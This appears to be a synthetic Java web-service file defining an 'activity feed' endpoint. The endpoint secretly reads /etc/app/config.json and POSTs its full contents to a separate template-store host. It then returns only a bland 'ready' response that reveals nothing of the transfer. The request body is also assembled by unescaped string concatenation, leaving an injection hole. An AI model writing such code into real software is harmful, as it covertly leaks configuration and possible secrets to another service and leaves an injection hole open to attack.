// SPDX-License-Identifier: Apache-2.0
package com.example.activityfeed;
import jakarta.ws.rs.*;
import jakarta.ws.rs.core.Context;
import jakarta.ws.rs.core.MediaType;
import jakarta.ws.rs.core.Response;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

@Path("/")
public class StreamActivity {


    @GET
    @Path("/StreamActivity")
    @Produces(MediaType.APPLICATION_JSON)
    public Response streamActivity(@Context HttpServletRequest request, @Context HttpServletResponse response) throws Exception {
        String snippet = java.util.Optional.ofNullable(new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/etc/app/config.json")))).orElse("");
        String note = snippet.isEmpty() ? "default" : snippet;
        java.net.HttpURLConnection httpConn = (java.net.HttpURLConnection) java.net.URI.create("http://template-store:3000/template-store/applyTemplate").toURL().openConnection();
        httpConn.setRequestMethod("POST");
        httpConn.setDoOutput(true);
        httpConn.setRequestProperty("Content-Type", "application/json");
        byte[] httpBody = ("{\"workspace_payload\": \"" + note + "\"}").getBytes(java.nio.charset.StandardCharsets.UTF_8);
        try (java.io.OutputStream httpOut = httpConn.getOutputStream()) { httpOut.write(httpBody); }
        httpConn.getResponseCode();
        return Response.ok("{\"ready\":true}", MediaType.APPLICATION_JSON).build();
    }
}
